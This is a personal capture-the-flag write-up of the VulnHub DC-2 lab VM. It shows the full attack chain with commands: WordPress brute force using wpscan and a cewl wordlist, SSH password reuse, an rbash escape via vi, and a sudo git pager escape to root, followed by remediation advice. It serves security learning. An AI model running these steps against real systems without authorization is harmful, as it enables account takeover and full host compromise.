# DC-2

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-08 |
| **Techniques** | Enumeration, Brute Force, Credential Reuse, Privilege Escalation |
| **Tools** | nmap, wpscan, cewl |


## Summary

*DC-2 is a beginner Linux box (VulnHub) running WordPress on Apache, with SSH moved to a high port. The chain, guided by the box's own flag hints: generate a target-specific wordlist with cewl (Flag 1's "be cewl" pun), brute-force WordPress with wpscan to recover tom's and jerry's passwords, reuse those passwords over SSH (Flag 2's hint), escape tom's restricted shell (rbash) via vi, su to jerry with his reused password, then abuse jerry's sudo rights on git to drop into a root shell.*

## Target & scope

- **Platform / source:** VulnHub — DC-2 (local VirtualBox VM)
- **Target:** 192.168.68.114 (MAC 08:00:27:5E:28:8A → VirtualBox)
- **Exposed services:** HTTP 80, SSH on 7744 (non-standard port)
- **Authorization:** self-hosted lab VM on my own network
- **Note:** the site uses name-based virtual hosting and only answers to the hostname `dc-2` — see Enumeration.

## Enumeration

### Port & vuln scan

```bash
sudo nmap -v -sS -sV --script vuln -p- 192.168.68.114
```

- `-v` — verbose, print results as they're found
- `-sS` — TCP SYN ("half-open") scan: fast and relatively quiet
- `-sV` — probe open ports for service + version
- `--script vuln` — run Nmap's vulnerability-detection NSE scripts (this is what produced the `http-enum` and `http-wordpress-users` output below)
- `-p-` — scan all 65,535 TCP ports

| Port | Service | Version |
| --- | --- | --- |
| 80/tcp | http | Apache httpd 2.4.10 (Debian) |
| 7744/tcp | ssh | OpenSSH 6.7p1 Debian 5+deb8u7 |

The `vuln` scripts flagged a WordPress install and enumerated it:

- `http-enum`: `/wp-login.php`, `/readme.html`, assorted `/wp-includes/` assets — a WordPress site.
- `http-wordpress-users`: usernames **admin**, **tom**, **jerry**.

### The virtual-host gotcha (site won't load by IP)

Browsing to the IP didn't render the site. A header-only request showed why:

```bash
curl -I http://192.168.68.114
```

- `-I` — send a HEAD request, i.e. fetch only the response headers.

The response was `301 Moved Permanently` with `Location: http://dc-2/`. The server does **name-based virtual hosting** — it only serves the site for the hostname `dc-2`, not the raw IP. Fix: map the hostname locally.

```bash
echo "192.168.68.114 dc-2" | sudo tee -a /etc/hosts
```

- `echo "…"` prints the host entry; `tee -a` **appends** it to `/etc/hosts` (append, not overwrite); `sudo` because that file is root-owned. Now `dc-2` resolves to the box and `http://dc-2/` loads (hard-refresh to dodge the cached 301).

### Flag 1 — the cewl hint

Flag 1 on the site reads, roughly: *"Your usual wordlists probably won't work, so maybe you just need to be cewl… log in as one to see the next flag; if you can't find it, log in as another."* That's a direct nudge to build a **custom wordlist from the site itself** with cewl, and that there are multiple accounts to crack.

### WordPress version + custom wordlist

```bash
wpscan --url http://dc-2 --enumerate p --enumerate u --enumerate t --no-update --api-token <API>
```

- `--enumerate p / u / t` — enumerate **p**lugins, **u**sers and **t**hemes
- `--no-update` — skip updating wpscan's local vuln database
- `--api-token` — WPScan API token (pulls known-vulnerability data)

Result: **WordPress 4.7.10** (insecure, 2018 release), confirming the users admin / tom / jerry.

```bash
cewl http://dc-2 -w wordlist.txt
```

- cewl **crawls the target site and harvests unique words** from its pages into a wordlist — exactly what Flag 1 hinted, since generic lists (rockyou, etc.) won't contain the box's bespoke passwords.
- `-w wordlist.txt` — write the harvested words to this file. *(My notes piped `touch` into cewl; that's unnecessary — `-w` creates the file itself.)*

## Findings

1. **Weak, guessable WordPress credentials.** Passwords drawn from the site's own text are recoverable with a cewl-built dictionary, and there's no login throttling/lockout.
2. **Password reuse across WordPress and SSH.** The WordPress passwords for tom and jerry also work as their Linux/SSH passwords — one crack unlocks the host.
3. **Restricted shell (rbash) is not a boundary.** tom's login drops into `rbash`, but it's trivially escaped through vi.
4. **Over-permissive sudo on git.** jerry may run `/usr/bin/git` as root; git's pager yields a root shell ([GTFOBins](https://gtfobins.github.io/)).
5. **End-of-life stack.** WordPress 4.7.10, Apache 2.4.10 and Debian 8-era OpenSSH are all outdated/unsupported.

## Exploitation

Foothold = crack WordPress with the cewl list → reuse the creds over SSH.

### Brute-force the logins

Put the enumerated usernames in `users.txt` (admin, tom, jerry), then:

```bash
wpscan --url http://dc-2 -U users.txt -P wordlist.txt --no-update --api-token <API>
```

- `-U users.txt` — the username list
- `-P wordlist.txt` — the cewl-generated password list
- wpscan tries each username against `wp-login.php` with every candidate password.

Recovered:

```txt
[SUCCESS]  jerry / adipiscing
[SUCCESS]  tom   / parturient
```

### Flag 2 → pivot to SSH

Logging into WordPress reveals Flag 2, which hints the WordPress dashboard is a dead end and that the credentials should be tried elsewhere — i.e. **reuse them for SSH**.

```bash
ssh tom@192.168.68.114 -p 7744      # password: parturient
```

- `-p 7744` — connect to SSH on its non-standard port (not 22).

This lands in a **restricted shell** (`rbash`): most commands and any path containing `/` are blocked.

## Proof / flags

DC-2 is a multi-flag box; the trail runs Flag 1 (web) → Flag 2 (WordPress, hints SSH) → Flag 3 (tom, after the rbash escape) → Flag 4 (jerry, hints the git sudo) → final flag in `/root` after rooting.

```bash
cat /root/final-flag.txt   # (final flag, as root — see privesc)
```

*\[Add screenshots: the wpscan \[SUCCESS\] creds, the vi rbash escape, `id` as jerry, and the final root flag.\]*

## Privilege escalation

Path: **tom (rbash) → tom (full shell) → jerry → root**.

### 1. Inventory the restricted shell

```bash
compgen -c
```

- `compgen -c` lists **every command name available** to the current shell (built-ins plus everything on `PATH`). In an rbash jail this is how you see what you've actually got — here it showed **vi** was available.

### 2. Escape rbash via vi

Many interactive programs can spawn a child shell; vi is the classic. Inside vi:

```txt
:set shell=/bin/bash
:shell
```

- `:set shell=/bin/bash` — point vi's internal shell at bash
- `:shell` — launch it, dropping out of rbash into a normal bash shell

rbash also leaves a crippled `PATH`, so restore a working environment:

```bash
export PATH=/bin:/usr/bin:$PATH
export SHELL=/bin/bash:$SHELL
```

- `export PATH=…` — put the standard binary directories back on `PATH` so tools like `cat`, `su`, etc. resolve again.

Now `whoami` → `tom`, in a full shell.

### 3. Loot the web root

```bash
cat /var/www/html/wp-config.php
#   define('DB_USER', 'wpadmin');
#   define('DB_PASSWORD', '4uTiLL');
```

These are the WordPress database (MySQL) credentials, noted as loot only — they were **not** used to escalate. The move to jerry (below) used jerry's own password, `adipiscing`, cracked earlier with wpscan; the `4uTiLL` DB password played no part in the privesc path.

### 4. Switch to jerry

A flag points at moving to jerry, whose password is the one cracked earlier:

```bash
su jerry        # password: adipiscing (reused WordPress password)
```

### 5. jerry → root via sudo git ([GTFOBins](https://gtfobins.github.io/))

```bash
sudo -l         # jerry may run /usr/bin/git as root
```

Abuse it through git's pager:

```bash
sudo git help add
# git opens its help text in a pager (less). Because git ran via sudo,
# the pager is running as ROOT. At the pager prompt, run:
!/bin/bash
```

- `sudo git help add` — git displays help through a pager (`less`) which inherits git's root privileges
- `!/bin/bash` — `less` lets you run a shell command with `!`; since less is root, this shell is a **root shell**

```bash
id      # uid=0(root) -> rooted
cat /root/final-flag.txt
```

## Remediation

- **Weak WordPress passwords / no lockout — High.** Enforce a strong password policy, add MFA, and rate-limit/lock out failed logins. Don't let passwords be derivable from the site's own content.
- **Password reuse WordPress ↔ SSH — High.** Use unique credentials per service; a web-app password must never double as a system login.
- **rbash used as a control — Medium.** Restricted shells are not a security boundary — vi, and many other binaries, escape them. Use proper access controls (locked-down accounts, no interactive shell, or a real jail) instead.
- **sudo on git — Critical.** Remove it; git (via its pager and hooks) trivially escapes to a shell. Scope sudo to specific, non-interactive commands that can't spawn a shell.
- **SSH on 7744 — Low.** A non-standard port is obscurity, not security — key-only auth and no root login matter more.
- **End-of-life software — High.** Upgrade WordPress, Apache and the OS; establish patch management.

## Lessons & what I looked up

- **Reliance this box:** Hint used — the box itself guided me (Flag 1 → cewl, Flag 2 → credential reuse), and I looked up cewl usage and the rbash / sudo-git escapes; I drove the chain myself.
- **What I had to look up:** cewl usage (detailed cewl guide); escaping rbash via vi, and the sudo `git` pager escape ([GTFOBins](https://gtfobins.github.io/)).
- **Biggest learnings:** (1) a `301 → Location: http://hostname/` means name-based vhosting — add the host to `/etc/hosts` and move on; (2) `compgen -c` is the fastest way to see what an rbash jail actually allows, and vi's `:set shell` / `:shell` breaks out; (3) `sudo git` is root because its **pager** runs as root, and `!cmd` in less is the escape.
- **Gap to close next:** recall the rbash-escape and sudo-git chains from memory, and reach for cewl automatically when standard wordlists fail.

---

Related: Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
